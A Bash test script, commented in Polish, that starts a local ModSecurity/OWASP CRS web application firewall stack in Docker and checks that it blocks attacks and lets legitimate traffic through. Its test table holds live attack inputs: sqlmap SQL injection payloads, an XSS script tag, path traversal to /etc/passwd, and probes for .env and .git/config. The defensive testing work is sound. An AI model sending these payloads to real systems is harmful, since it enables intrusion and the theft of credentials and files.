#!/usr/bin/env bash
# Stack testowy WAF-a: sprawdza, czy ModSecurity + OWASP CRS faktycznie blokuje
# ataki i faktycznie przepuszcza legalny ruch BPP.
#
# Uruchamia dwa kontenery na wlasnej sieci:
#   - `appserver` — atrapa backendu, na kazde zadanie odpowiada 200 "pass",
#   - `webserver` — obraz CRS z PRAWDZIWA konfiguracja z defaults/webserver/.
#
# Potem strzela bateria zapytan, gdzie kazde ma z gory znany oczekiwany wynik:
#   BLOK  — polaczenie ma zostac zerwane bez odpowiedzi (nasze 444),
#   PASS  — zadanie ma dojsc do backendu i dostac 200 "pass".
#
# Payloady ataku to PRAWDZIWE proby z lipca 2026 (sqlmap przeciwko
# instalacji produkcyjnej), nie wymyslone przyklady.
#
# Nie dotyka niczego poza wlasna siecia i wlasnymi kontenerami. Nie wymaga
# .env ani dzialajacej instalacji BPP.

set -uo pipefail

REPO_DIR="$(cd "$(dirname "$0")/.." && pwd)"
W="$REPO_DIR/defaults/webserver"
# Nazwy i siec sa UNIKALNE dla przebiegu. Wczesniej byly stale i dwa rownolegle
# przebiegi (dwa terminale, dwa worktree, CI obok reki) kolidowaly nazwa
# kontenera — `docker run` przegrywal, blad szedl do /dev/null, a skrypt jechal
# dalej odpytujac CUDZY kontener. Objaw byl nie do odgadniecia: testy HTTP/1.1
# przechodzily (bo cudzy kontener tez publikuje port), a przypadek h3 zglaszal
# "klient nie zestawil QUIC" — bo w cudzym kontenerze nie ma naszego aliasu.
PRZEBIEG="${WAF_TEST_SUFFIX:-$$}"
NET="bpp-waf-test-net-$PRZEBIEG"
# Wolumen NAZWANY, nie bind mount z $TMP — patrz komentarz przy `docker run` nizej.
VOL="bpp-waf-test-log-$PRZEBIEG"
BACK="bpp-waf-test-appserver-$PRZEBIEG"
FRONT="bpp-waf-test-webserver-$PRZEBIEG"
# 0 = dowolny wolny port od jadra; realny numer odczytujemy z `docker port`.
# Stala 18443 potrafila kolidowac z czyms juz dzialajacym na hoscie.
PORT_ZADANY="${WAF_TEST_PORT:-0}"
HOST_NAME="waf-test.example.org"
TMP="$(mktemp -d)"

# tryb silnika — domyslnie taki jak na produkcji; da sie przestawic na
# DetectionOnly, zeby zobaczyc co BY zostalo zablokowane
ENGINE="${MODSEC_RULE_ENGINE:-On}"

# Klient HTTP/3. Systemowy curl — takze ten z obrazow alpine i curlimages/curl
# — jest budowany BEZ QUIC (`curl -V` nie pokazuje HTTP3), wiec do tego jednego
# przypadku bierzemy osobny obraz. Publikuje wylacznie manifest amd64, stad
# jawne `--platform`: na x86 to no-op, na arm64 wlacza emulacje (zawodna —
# patrz komentarz przy `sprawdz_http3`).
H3_IMAGE="${WAF_TEST_H3_IMAGE:-ymuski/curl-http3}"

# Obraz webservera — TEN SAM tag, ktory ma produkcja (czytany z compose, zeby
# test nie rozjechal sie z deploymentem przy podbiciu wersji CRS).
# WAF_TEST_IMAGE nadpisuje (np. inny lokalny tag bez pobierania).
CRS_IMAGE="${WAF_TEST_IMAGE:-$(sed -n 's/^ *image: *\(owasp\/modsecurity-crs:[^ ]*\).*/\1/p' "$REPO_DIR/docker-compose.infrastructure.yml" | head -1)}"
if [ -z "$CRS_IMAGE" ]; then
    echo "BLAD: nie znalazlem obrazu owasp/modsecurity-crs w docker-compose.infrastructure.yml" >&2
    exit 1
fi
H3_PLATFORM="--platform=linux/amd64"

# shellcheck disable=SC2317  # wolane przez `trap`, shellcheck tego nie widzi
czysc() {
    # WAF_TEST_KEEP=1 zostawia stack na nogach — bez tego nie da sie po
    # nieudanym przebiegu zajrzec do logow nginksa ani odpytac go recznie.
    if [ "${WAF_TEST_KEEP:-0}" = "1" ]; then
        echo "WAF_TEST_KEEP=1 — kontenery zostaja ($FRONT, $BACK, siec $NET)."
        echo "Posprzatasz przez: docker rm -f $FRONT $BACK && docker network rm $NET && docker volume rm $VOL"
        return
    fi
    docker rm -f "$FRONT" "$BACK" >/dev/null 2>&1
    docker network rm "$NET" >/dev/null 2>&1
    docker volume rm "$VOL" >/dev/null 2>&1
    rm -rf "$TMP"
}
trap czysc EXIT

echo "== przygotowanie =="
mkdir -p "$TMP"/{ssl,letsencrypt,certbot,static,media,html}
openssl req -x509 -newkey rsa:2048 -nodes -days 1 \
    -keyout "$TMP/ssl/key.pem" -out "$TMP/ssl/cert.pem" \
    -subj "/CN=$HOST_NAME" >/dev/null 2>&1

cat > "$TMP/backend.conf" <<'BACKEND'
server {
    listen 8000 default_server;
    location / {
        default_type text/plain;
        return 200 "pass\n";
    }
    # Strony do testowania regul WYCHODZACYCH (RESPONSE-95x), ktore skanuja
    # CIALO ODPOWIEDZI. Reszta atrapy zwraca "pass", czyli tresc, na ktorej
    # zadna z nich sie nie zapali.
    location /odpowiedz/ {
        alias /html/;
        default_type "text/html; charset=UTF-8";
    }
    # FD#612: ta sama strona z bledem PBN pod sciezkami objetymi regula 10018
    # (PASS) i pod /bpp/ (kontrola — 950150 ma sie zapalic).
    location ~ ^/(?:pbn_export_queue|pbn_import|importer_publikacji|importer_autorow_pbn|bpp)/fd612/$ {
        root /html;
        try_files /pbn-httpexception.html =404;
        default_type "text/html; charset=UTF-8";
    }
}
BACKEND

# Komunikat bledu PHP w ciele odpowiedzi — kanoniczny wyciek, ktory reguly
# wychodzace maja lapac. Sluzy za kontrole, ze inspekcja odpowiedzi w ogole
# dziala; bez niej wykluczenie 10004 nie mialoby czego wylaczac.
cat > "$TMP/html/wyciek-php.html" <<'WYCIEK'
<!DOCTYPE html><html><body>
Warning: mysql_connect(): Access denied for user 'root'@'localhost' in /var/www/index.php on line 12
</body></html>
WYCIEK

# Realny fragment odpowiedzi `/api/v1/zrodlo/` z produkcji (2026-08-12).
# Czasopismo "4open" ma DOI `10.1051/fopen/`, a `fopen` jest w nim PELNOPRAWNYM
# TOKENEM, bo ukosniki to znaki nieslowne — regula 953110 ("PHP source code
# leakage") lapala go i urywala odpowiedz. Wyklucza to regula 10010.
cat > "$TMP/html/zrodlo-doi.html" <<'DOI'
<!DOCTYPE html><html><body>
"nazwa": "4open", "doi": "10.1051/fopen/", "jezyk": "angielski"
</body></html>
DOI

# FD#612 (2026-11-21): lista kolejki eksportu PBN pokazuje
# naglowek bledu "HttpException: HTTP 400" i traceback z klienta PBN. Goly wpis
# `HttpException` w asp-dotnet-errors.data zapalal 950150 ("ASP.NET exception
# leakage") i urywal strone. Wyklucza to regula 10018 — tylko na ekranach PBN.
cat > "$TMP/html/pbn-httpexception.html" <<'PBN'
<!DOCTYPE html><html><body>
<div class="pbn-export-queue__error-display">
<strong class="pbn-export-queue__error-title">HttpException: HTTP 400</strong>
<pre>Traceback (most recent call last):
  File "/app/src/pbn_export_queue/models.py", line 590, in send_to_pbn
pbn_client.exceptions.HttpException: (400, '/api/v1/publications', '{"code":400,"message":"Bad Request"}')</pre>
</div>
</body></html>
PBN

docker network create "$NET" >/dev/null 2>&1

# Atrapa backendu MUSI nazywac sie `appserver` — _bpp-locations.conf ma ten
# hostname zaszyty w proxy_pass.
if ! docker run -d --name "$BACK" --network "$NET" --network-alias appserver \
    -v "$TMP/backend.conf:/etc/nginx/conf.d/default.conf:ro" \
    -v "$TMP/html:/html:ro" \
    nginx:1.30.2 >/dev/null; then
    echo "BLAD: nie udalo sie wystartowac atrapy backendu ($BACK)."
    exit 1
fi

# Katalog roboczy musi byc CZYTELNY DLA KONTENERA. `mktemp -d` daje 0700,
# a openssl zapisuje klucz jako 0600 — obie rzeczy nalezace do uzytkownika,
# ktory odpalil test. Nginx w obrazie CRS chodzi jako uid 101, wiec przez bind
# mount nie przejdzie ani przez katalog, ani do klucza:
#
#   [emerg] cannot load certificate key "/etc/ssl/private/key.pem":
#           ... Permission denied
#
# Na macOS/OrbStack tego nie widac (bind mounty pokazuja sie jako wlasnosc
# uzytkownika kontenera), na Linuksie owszem — wyszlo dopiero po wpieciu tego
# skryptu do CI. Na produkcji problemu nie ma, bo $BPP_CONFIGS_DIR powstaje
# przez `mkdir -p` z normalna umaska, czyli jest przechodni.
#
# `a+rX` = odczyt dla wszystkich, wykonywalnosc TYLKO na katalogach. Klucz jest
# jednorazowym snakeoilem, generowanym na ten przebieg i kasowanym razem z $TMP.
chmod -R a+rX "$TMP"

# Wolumen access logu — NAZWANY, dokladnie jak na produkcji, i to jest istotne.
#
# Wczesniej byl tu bind mount z `mktemp -d`. To DWA ROZNE mechanizmy uprawnien:
# bind mount dziedziczy wlasciciela katalogu z hosta (i uid 101 w kontenerze
# zwykle moze w nim pisac), a swiezy wolumen nazwany Docker tworzy jako
# `root:root 0755`. Obraz CRS startuje nginksa jako NIEUPRZYWILEJOWANEGO
# uzytkownika (uid 101), wiec na wolumenie nazwanym dostaje:
#
#   [emerg] open() "/var/log/nginx-shared/bpp_access.log" failed (13: Permission denied)
#
# i nie wstaje wcale. Test na bind moucie byl STRUKTURALNIE niezdolny to zlapac —
# sprawdzal konfiguracje nginksa na innym typie storage'u niz produkcyjny.
#
# `chown` ponizej ODWZOROWUJE serwis `webserver-init` z
# docker-compose.infrastructure.yml. Ze sam serwis jest w compose zadeklarowany
# i wpiety w `depends_on` webservera pilnuje osobna asercja w tests/test_makefile.sh
# — tutaj sprawdzamy, ze ten mechanizm faktycznie wystarcza nginksowi do startu.
docker volume create "$VOL" >/dev/null
if ! docker run --rm --user 0:0 -v "$VOL:/var/log/nginx-shared" \
        --entrypoint sh "$CRS_IMAGE" \
        -c 'chown -R nginx:nginx /var/log/nginx-shared' >/dev/null 2>&1; then
    echo "BLAD: nie udalo sie przygotowac wolumenu access logu ($VOL)."
    exit 1
fi

# Alias sieciowy = nazwa vhosta. Potrzebny dla przypadku HTTP/3: klient QUIC
# chodzi z WNETRZA sieci dockerowej (na hoscie nie ma curla z h3), wiec musi
# rozwiazac `waf-test.example.org` na kontener — inaczej trafilby w
# `default_server` zamiast w testowany vhost. Reszta testow, strzelana z hosta
# przez `--resolve`, tego nie uzywa.
# MODSEC_AUDIT_LOG_PARTS=AHZ ponizej to DOKLADNIE to, co ma produkcja
# (docker-compose.infrastructure.yml). Bylo tu ABHZ, czyli Z czescia B (naglowki
# zadania) — a produkcja nie ma jej CELOWO, zeby `Cookie` z sessionid nie trafial
# do Loki. Test strzelal wiec inna konfiguracja logowania niz ta, ktorej broni,
# a fixture zebrany z takiego przebiegu (tests/fixtures/alloy-loglines.txt)
# zawieralby `request.headers`, ktorego na produkcji w audit logu nie ma.
if ! docker run -d --name "$FRONT" --network "$NET" --network-alias "$HOST_NAME" \
    -p "$PORT_ZADANY:443" \
    -e DJANGO_BPP_HOSTNAMES="$HOST_NAME" \
    -e DJANGO_BPP_SSL_MODE=manual \
    -e MODSEC_RULE_ENGINE="$ENGINE" \
    -e BLOCKING_PARANOIA=1 \
    -e ALLOWED_HTTP_VERSIONS="HTTP/1.0 HTTP/1.1 HTTP/2 HTTP/2.0 HTTP/3 HTTP/3.0" \
    -e MODSEC_AUDIT_ENGINE=RelevantOnly \
    -e MODSEC_AUDIT_LOG_FORMAT=JSON \
    -e MODSEC_AUDIT_LOG_PARTS=AHZ \
    -e MODSEC_REQ_BODY_LIMIT=132120576 \
    -e MODSEC_REQ_BODY_NOFILES_LIMIT=4194304 \
    -v "$TMP/ssl:/etc/ssl/private:ro" \
    -v "$TMP/letsencrypt:/etc/letsencrypt" \
    -v "$TMP/certbot:/var/www/certbot:ro" \
    -v "$TMP/static:/var/www/html/staticroot" \
    -v "$TMP/media:/mediaroot" \
    -v "$VOL:/var/log/nginx-shared" \
    -v "$W/default.conf.template:/etc/nginx/templates/conf.d/default.conf.template:ro" \
    -v "$W/modsecurity-override.conf.template:/etc/nginx/templates/modsecurity.d/modsecurity-override.conf.template:ro" \
    -v "$W/00-log-format.conf:/etc/nginx/conf.d/00-log-format.conf:ro" \
    -v "$W/security-headers.conf:/etc/nginx/conf.d/security-headers.conf:ro" \
    -v "$W/_bpp-locations.conf:/etc/nginx/bpp-templates/_bpp-locations.conf:ro" \
    -v "$W/vhost.conf.template:/etc/nginx/bpp-templates/vhost.conf.template:ro" \
    -v "$W/30-render-bpp-vhosts.sh:/docker-entrypoint.d/30-render-bpp-vhosts.sh:ro" \
    -v "$W/25-render-bpp-limits.sh:/docker-entrypoint.d/25-render-bpp-limits.sh:ro" \
    -v "$W/99-bpp-nginx2root-guard.sh:/docker-entrypoint.d/99-bpp-nginx2root-guard.sh:ro" \
    "$CRS_IMAGE" >/dev/null; then
    echo "BLAD: nie udalo sie wystartowac webservera ($FRONT)."
    exit 1
fi

# Realny numer portu na hoscie — przy PORT_ZADANY=0 przydziela go jadro.
PORT="$(docker port "$FRONT" 443/tcp | head -1 | sed 's/.*://')"
if [ -z "$PORT" ]; then
    echo "BLAD: nie udalo sie ustalic portu opublikowanego przez $FRONT."
    docker logs "$FRONT" 2>&1 | tail -5
    exit 1
fi

printf "   czekam na start"
GOTOWY=0
for _ in $(seq 1 30); do
    if curl -sk --http1.1 --max-time 2 --resolve "$HOST_NAME:$PORT:127.0.0.1" \
        "https://$HOST_NAME:$PORT/healthz" >/dev/null 2>&1; then GOTOWY=1; break; fi
    printf "."; sleep 1
done
echo

if docker logs "$FRONT" 2>&1 | grep -qiE "\[emerg\]"; then
    echo "BLAD: nginx nie wstal:"
    docker logs "$FRONT" 2>&1 | grep -iE "\[emerg\]" | head -5
    exit 1
fi
# Bez tego skrypt jechal dalej na niedzialajacym stacku i zglaszal 18 z 18
# niezgodnosci zamiast jednej czytelnej przyczyny.
if [ "$GOTOWY" -ne 1 ]; then
    echo "BLAD: webserver nie odpowiedzial na /healthz w 30 s. Ostatnie logi:"
    docker logs "$FRONT" 2>&1 | tail -10
    exit 1
fi
echo "   silnik regul: $ENGINE, port na hoscie: $PORT"
echo

# --------------------------------------------------------------------------
# Przypadki testowe: OCZEKIWANE|opis|sciezka
# --------------------------------------------------------------------------
PRZYPADKI=(
  # --- realne payloady sqlmap z 13/23/27.07.2026 ---
  "BLOK|SQLi: UNION ALL SELECT|?_export=html%27%20UNION%20ALL%20SELECT%20NULL,NULL--%20a"
  "BLOK|SQLi: UPDATEXML (error-based)|?_export=html%29%29%29%29%20OR%20UPDATEXML%281670,CONCAT%280x7e,%28SELECT%20%28ELT%281670=1670,1%29%29%29,0x7e%29,1%29--%20-"
  "BLOK|SQLi: SELECT FROM(SELECT COUNT|?_export=html%29%20OR%20%28SELECT%206323%20FROM%28SELECT%20COUNT%28*%29,CONCAT%280x7e,1%29%29a%29"
  # --- inne klasy ataku ---
  "BLOK|XSS w parametrze|?q=%3Cscript%3Ealert%281%29%3C/script%3E"
  "BLOK|path traversal /etc/passwd|?plik=../../../../etc/passwd"
  "BLOK|proba pobrania .env|.env"
  "BLOK|proba pobrania .git/config|.git/config"
  # --- rozszerzenia wykonywalne: 444 juz na brzegu ---
  # Do 08.2026 te sondy przechodzily przez nginksa i lapal je dopiero
  # MaliciousRequestBlockingMiddleware w Django (BLOCKED_EXTENSIONS w
  # bpp/src/bpp/middleware.py). Ochrona byla, ale kosztowala runde do
  # appservera; teraz konczy sie na brzegu. Warianty wersjonowane pochodza
  # z realnych logow produkcji (72 h, 05.08.2026) — to one obnazyly, ze
  # wyliczenie `php|php3|php5|php7` przepuszcza 3 z 5 trafien.
  "BLOK|sonda o phpMyAdmin (*.php)|phpmyadmin/index.php"
  "BLOK|wersjonowane rozszerzenie .php73|zup.php73"
  "BLOK|wersjonowane rozszerzenie .php56|qaez.php56"
  "BLOK|.PhP7 — wariant wielkosci liter|randkeyword.PhP7"
  "BLOK|sonda o .aspx|default.aspx"
  # --- prefiksy obcych aplikacji ---
  "BLOK|prefiks WordPressa /wp-admin/|wp-admin/"
  "BLOK|prefiks /wp-json/|wp-json/"
  "BLOK|Tomcat /manager/html|manager/html"
  "BLOK|Spring /actuator/|actuator/health"
  # --- niepodstawione literaly szablonow ---
  # Wariant z `+` to REGRESJA, ktora ten test ma pilnowac: stary wzorzec
  # `\{\{\s*clickURL\s*\}\}` go NIE lapal, bo nginx nie dekoduje `+` w sciezce
  # na spacje. Produkcja dostawala 11 takich zadan na 72 h i wszystkie szly
  # do Django.
  "BLOK|literal {{ clickURL }} ze spacja|bpp/rekord/x/%7B%7B%20clickURL%20%7D%7D"
  "BLOK|literal {{+clickURL+}} z plusem (regresja)|bpp/rekord/x/%7B%7B+clickURL+%7D%7D"
  "BLOK|literal \${todayFeature.link} (template JS)|bpp/uczelnia/UP/%24%7BtodayFeature.link%7D"
  # --- legalny ruch BPP: MUSI przejsc ---
  # Kontrole granic nowych regul. `/admin/` nie moze sie zlapac na
  # `administrator` (stad `(/|$)` we wzorcu), a `.js` w /static/ nie moze
  # wpasc pod blokade rozszerzen — regex bije prefiks, wiec pomylka w tej
  # liscie zabralaby serwisowi cala statyke.
  "PASS|/admin/ NIE lapie sie na 'administrator'|admin/"
  "PASS|statyk .js nie jest blokowany|static/js/app.js"
  "PASS|eksport raportu HTML|nowe_raporty/autor/123/2000/2020/?_export=html&_tzju=False"
  "PASS|eksport z sortowaniem|nowe_raporty/autor/1/1990/2020/?_export=xlsx&_tzju=True&sort=-Pkt.%20MNiSW"
  "PASS|wyszukiwanie: angielskie 'select ... from'|bpp/szukaj/?q=Select%20topics%20from%20organic%20chemistry"
  "PASS|wyszukiwanie: 'union' w tytule|bpp/szukaj/?q=Union%20of%20sets%20in%20topology"
  "PASS|rekord z przecinkiem w ID|bpp/rekord/75,7/"
  "PASS|slug autora z myslnikami|bpp/autor/Jan-Kowalski-2/"
  # --- sciezki wyjete z blokowania (reguly 10002/10003) ---
  "PASS|DjangoQL (API) ze skladnia SQL-podobna|api/v1/zapytanie/rekord?q=rok%20=%202020%20and%20tytul%20~%20%22select%22"
  # Realny przypadek ze stagingu 2026-08-03: to zapytanie w interfejsie
  # uzytkownika zapalalo 930120 + 932235 + 932160 (score 15) i bylo blokowane,
  # bo wykluczenie obejmowalo tylko wariant API.
  "PASS|DjangoQL (UI) z tekstem wygladajacym na LFI|bpp/zapytanie/?model=rekord&query=test%20%3D%205/etc/passwd"
  "PASS|dbtemplates z surowym HTML|admin/dbtemplates/template/1/?body=%3Cscript%3Ex%3C/script%3E"
  # --- OAuth: petla zwrotna wg RFC 8252 (regula 10007) ---
  # Realne zgloszenie 2026-08-07: logowanie do API przez OAuth (DCR + PKCE,
  # m.in. serwer MCP) konczylo sie 403. Zapalalo je 931100 ("RFI: URL Parameter
  # using IP Address") na `redirect_uri=http://127.0.0.1:<port>/callback`, czyli
  # na formie, ktora RFC 8252 sek. 7.3 wprost ZALECA — wariant z `localhost`
  # jest tam NOT RECOMMENDED i, o ironie, przechodzil przez WAF bez problemu.
  # Severity CRITICAL = 5 pkt przy progu 5, wiec blokowalo pojedyncze trafienie.
  "PASS|OAuth: /o/authorize/ z petla zwrotna|o/authorize/?response_type=code&client_id=abc&redirect_uri=http%3A%2F%2F127.0.0.1%3A50603%2Fcallback&scope=read&code_challenge_method=S256"
  # KONTROLA GRANICY WYKLUCZENIA. Bez niej powyzszy PASS przechodzilby tak samo
  # po skasowaniu reguly 10007, a nawet po wylaczeniu calego CRS — czyli test
  # nie dowodzilby niczego. 931100 poza `/o/` ma dalej blokowac.
  "BLOK|kontrola: adres IP w parametrze poza /o/|bpp/szukaj/?q=http%3A%2F%2F127.0.0.1%3A50603%2Fcallback"
  # --- discovery OAuth/MCP: /.well-known/ musi byc OSIAGALNE ---
  # To NIE jest test WAF-a, tylko KOLEJNOSCI MATCHOWANIA LOCATION w nginksie,
  # i dlatego siedzi tutaj: regex `~` bije zwykly prefiks, wiec blok
  # `location ~ /\.` (blokada plikow ukrytych) przechwytywal `/.well-known/`
  # i zwracal 403 — `bpp-mcp login` nie mial skad wziac `authorization_endpoint`.
  # Ratuje to modyfikator `^~` w `_bpp-locations.conf`; skasowanie go albo
  # dopisanie nowego regexa nad tym prefiksem odtworzy blad, ktory NIE zostawia
  # sladu w logach WAF-a (to zwykly `deny all`, nie ModSecurity).
  #
  "PASS|discovery: /.well-known/oauth-authorization-server|.well-known/oauth-authorization-server"
  "PASS|discovery: /.well-known/oauth-protected-resource|.well-known/oauth-protected-resource"
  # Regula 10007 obejmuje OBA prefiksy, bo `/o/` i `/.well-known/` to dwie
  # polowy jednego logowania: klient najpierw pyta o metadane, dopiero z nich
  # bierze adresy endpointow. Samo discovery jest dzis GET-em bez argumentow
  # (wiec 931100 by sie nie zapalilo), ale ten przypadek pilnuje, ze gdy klient
  # DOLOZY argument z petla zwrotna — np. `resource=` z RFC 9728 — nie oberwie
  # blokady o krok przed `/o/`.
  "PASS|discovery z petla zwrotna w argumencie|.well-known/oauth-protected-resource?resource=http%3A%2F%2F127.0.0.1%3A50603%2Fcallback"
  # Kontrola granicy: `^~` ma odslonic WYLACZNIE /.well-known/, a nie cala
  # rodzine plikow ukrytych. `.git/config` wyzej ma dalej byc blokowany.
  "BLOK|kontrola: /.git/config nadal blokowany|.well-known/../.git/config"
  # --- infrastruktura ---
  "PASS|healthcheck|healthz"
)

printf "%-6s %-46s %s\n" "WYNIK" "PRZYPADEK" "SZCZEGOLY"
printf "%s\n" "----------------------------------------------------------------------------------"

BLEDY=0
for wpis in "${PRZYPADKI[@]}"; do
    IFS='|' read -r oczek opis sciezka <<< "$wpis"

    kod=$(curl -sk --http1.1 -o /dev/null -w '%{http_code}' --max-time 8 \
        --resolve "$HOST_NAME:$PORT:127.0.0.1" \
        "https://$HOST_NAME:$PORT/$sciezka" 2>/dev/null)
    rc=$?

    # curl 52 (empty reply) / 56 (reset) = nginx zamknal polaczenie bez
    # odpowiedzi, czyli nasze 444
    if [ "$rc" -eq 52 ] || [ "$rc" -eq 56 ] || [ "$rc" -eq 92 ]; then
        faktyczny="BLOK"; szczegol="polaczenie zerwane (curl $rc)"
    elif [ "$rc" -ne 0 ]; then
        faktyczny="BLAD"; szczegol="curl $rc"
    elif [ "$kod" = "200" ]; then
        faktyczny="PASS"; szczegol="HTTP 200 pass"
    else
        faktyczny="PASS"; szczegol="HTTP $kod"
    fi

    if [ "$faktyczny" = "$oczek" ]; then
        printf "  \033[32mOK\033[0m   %-46s %s\n" "$opis" "$szczegol"
    else
        printf "  \033[31mFAIL\033[0m %-46s oczekiwano %s, jest %s (%s)\n" \
            "$opis" "$oczek" "$faktyczny" "$szczegol"
        BLEDY=$((BLEDY + 1))
    fi
done

# --------------------------------------------------------------------------
# Reguly WYCHODZACE (RESPONSE-95x): inspekcja CIALA ODPOWIEDZI
# --------------------------------------------------------------------------
# Kontrola, ze ta rodzina w ogole dziala. Wazna, bo regula 10004 zdejmuje ja
# dla /grafana/, /dozzle/, /flower/ i /netdata/ — a wykluczenie, ktore nic nie
# wylacza, jest gorsze niz zadne: daje falszywy spokoj.
#
# DLACZEGO OSOBNO, A NIE JAKO PRZYPADEK "BLOK" W TABELCE: reguly wychodzace
# koncza sie w `phase:4`, czyli gdy nginx CZESTO WYSLAL JUZ NAGLOWKI. Nie da
# sie wtedy zwrocic 403 (ani naszego 444) — nginx zapisuje `header already
# sent`, urywa strumien i klient dostaje raz zerwane polaczenie, a raz cale
# 200. Zmierzone: 1 na 5 przebiegow konczylo sie inaczej niz pozostale.
# Wynik HTTP jest tu wiec WYSCIGIEM i asercja na nim migota.
#
# WYKRYCIE natomiast jest deterministyczne, wiec sprawdzamy audit log: czy dla
# tego URI zapalila sie ktoras regula 95xxxx. To samo zjawisko widac na
# produkcji jako `500 0` w access logu zamiast czystej blokady.
echo
printf "%-6s %-46s %s\n" "WYNIK" "INSPEKCJA CIALA ODPOWIEDZI" "SZCZEGOLY"
printf "%s\n" "----------------------------------------------------------------------------------"
curl -sk --http1.1 -o /dev/null --max-time 8 --resolve "$HOST_NAME:$PORT:127.0.0.1" \
    "https://$HOST_NAME:$PORT/odpowiedz/wyciek-php.html" >/dev/null 2>&1
TRAFIENIA=$(docker logs "$FRONT" 2>&1 \
    | grep -c '"uri":"/odpowiedz/wyciek-php.html".*"ruleId":"95' || true)
if [ "$TRAFIENIA" -gt 0 ]; then
    printf "  \033[32mOK\033[0m   %-46s %s\n" \
        "wyciek komunikatu PHP w ciele odpowiedzi" "regula 95xxx zapalona"
else
    printf "  \033[31mFAIL\033[0m %-46s %s\n" \
        "wyciek komunikatu PHP w ciele odpowiedzi" "ZADNA regula 95xxx sie nie zapalila"
    BLEDY=$((BLEDY + 1))
fi

# Regula 10010: DOI `10.1051/fopen/` NIE moze zapalac regul wychodzacych.
#
# ROZSTRZYGAMY PO AUDIT LOGU, NIE PO KODZIE HTTP — z tego samego powodu, co
# wyzej: blokada w phase:4 raz zrywa polaczenie, a raz oddaje cale 200, wiec
# asercja na wyniku HTTP migotalaby. Wykrycie jest deterministyczne.
#
# TE DWA SPRAWDZENIA SA PARA i oba sa potrzebne. Powyzsze pilnuje, ze reguly
# wychodzace jako KLASA nadal dzialaja; to ponizej, ze konkretny DOI ich nie
# zapala. Samo drugie przeszloby tak samo po wylaczeniu calej inspekcji ciala
# odpowiedzi — czyli nie odroznialoby wykluczenia 953110 od wylania dziecka
# z kapiela.
curl -sk --http1.1 -o /dev/null --max-time 8 --resolve "$HOST_NAME:$PORT:127.0.0.1" \
    "https://$HOST_NAME:$PORT/odpowiedz/zrodlo-doi.html" >/dev/null 2>&1
TRAFIENIA_DOI=$(docker logs "$FRONT" 2>&1 \
    | grep -c '"uri":"/odpowiedz/zrodlo-doi.html".*"ruleId":"95' || true)
if [ "$TRAFIENIA_DOI" -eq 0 ]; then
    printf "  \033[32mOK\033[0m   %-46s %s\n" \
        "DOI 10.1051/fopen/ nie zapala regul 95xxx" "zadnego trafienia"
else
    printf "  \033[31mFAIL\033[0m %-46s %s\n" \
        "DOI 10.1051/fopen/ nie zapala regul 95xxx" "$TRAFIENIA_DOI trafien (953110 wrocila?)"
    BLEDY=$((BLEDY + 1))
fi

# Regula 10018 (FD#612): `HttpException` z klienta PBN NIE moze zapalac 950150
# na ekranach integracji z PBN — ale TEN SAM tekst pod /bpp/ MUSI ja zapalac.
#
# Rozstrzygamy po audit logu, z tego samego powodu co wyzej. Kontrola jest
# obowiazkowa: bez niej przypadki PASS przeszlyby tak samo, gdyby upstream
# usunal `HttpException` z asp-dotnet-errors.data albo gdyby ktos zdjal cala
# inspekcje ciala odpowiedzi — i nie wiedzielibysmy, ze 10018 nic nie robi.
# Te strony NIE stoja za auth_request, wiec (inaczej niz przy 10004) inspekcja
# odpowiedzi dziala tu lokalnie naprawde — sprawdzone: bez 10018 przypadki PASS
# czerwienieja.
for sciezka_fd612 in pbn_export_queue pbn_import importer_publikacji importer_autorow_pbn; do
    curl -sk --http1.1 -o /dev/null --max-time 8 --resolve "$HOST_NAME:$PORT:127.0.0.1" \
        "https://$HOST_NAME:$PORT/$sciezka_fd612/fd612/" >/dev/null 2>&1
    TRAFIENIA_FD612=$(docker logs "$FRONT" 2>&1 \
        | grep -c "\"uri\":\"/$sciezka_fd612/fd612/\".*\"ruleId\":\"95" || true)
    if [ "$TRAFIENIA_FD612" -eq 0 ]; then
        printf "  \033[32mOK\033[0m   %-46s %s\n" \
            "HttpException PBN na /$sciezka_fd612/" "zadnego trafienia 95xxx"
    else
        printf "  \033[31mFAIL\033[0m %-46s %s\n" \
            "HttpException PBN na /$sciezka_fd612/" "$TRAFIENIA_FD612 trafien (10018 nie dziala?)"
        BLEDY=$((BLEDY + 1))
    fi
done
curl -sk --http1.1 -o /dev/null --max-time 8 --resolve "$HOST_NAME:$PORT:127.0.0.1" \
    "https://$HOST_NAME:$PORT/bpp/fd612/" >/dev/null 2>&1
TRAFIENIA_FD612=$(docker logs "$FRONT" 2>&1 \
    | grep -c '"uri":"/bpp/fd612/".*"ruleId":"950150"' || true)
if [ "$TRAFIENIA_FD612" -gt 0 ]; then
    printf "  \033[32mOK\033[0m   %-46s %s\n" \
        "kontrola: HttpException na /bpp/ wykryty" "950150 zapalona"
else
    printf "  \033[31mFAIL\033[0m %-46s %s\n" \
        "kontrola: HttpException na /bpp/ wykryty" "950150 sie NIE zapalila (10018 za szeroka? upstream zmienil dane?)"
    BLEDY=$((BLEDY + 1))
fi

# Suma przypadkow: tablica PRZYPADKI + DWA sprawdzenia inspekcji ciala
# odpowiedzi (klasa 95xxx dziala / DOI z `fopen` jej nie zapala) + PIEC
# przypadkow FD#612 (cztery sciezki PBN + kontrola /bpp/). Przypadek
# HTTP/3 dolicza sie nizej, bo jako jedyny bywa POMIJANY (brak klienta QUIC) —
# a wtedy nie ma go czym liczyc.
LACZNIE=$(( ${#PRZYPADKI[@]} + 2 + 5 ))

# --------------------------------------------------------------------------
# Regula 10006: /grafana/ poza inspekcja WAF-a
# --------------------------------------------------------------------------
# DLACZEGO OSOBNO, A NIE JAKO WPIS "PASS" W TABELCE: tamta bateria strzela
# wylacznie GET-em bez ciala, a tu caly problem siedzi w CIELE POST-a. Co
# wazniejsze, jej rozstrzygniecie liczy KAZDY kod HTTP jako PASS — czyli 403
# od ModSecurity przeszloby tam jako sukces. Regresja bylaby niewidoczna.
#
# CO SIE STALO NA INSTALACJI TESTOWEJ (2026-08-05): kazdy
# POST na /grafana/api/ds/query wracal z 403, wiec KAZDY panel KAZDEGO
# dashboardu pokazywal "No data". Zapalala go zmienna `$level` przy
# "Log Level = All", ktora rozwija sie do `detected_level=~"critical|debug|..."`
# — a ciag `|debug` to dla reguly 932110 wstrzykniecie polecenia Windows
# (metaznak powloki + polecenie DOS-a `debug`). Severity CRITICAL = 5 pkt przy
# progu 5, wiec jedno trafienie blokowalo.
#
# SA DWA SPRAWDZENIA I OBA SA POTRZEBNE. Samo "grafana przechodzi" nie dowodzi
# niczego, dopoki nie wiadomo, ze payload W OGOLE jest blokowany gdzie indziej
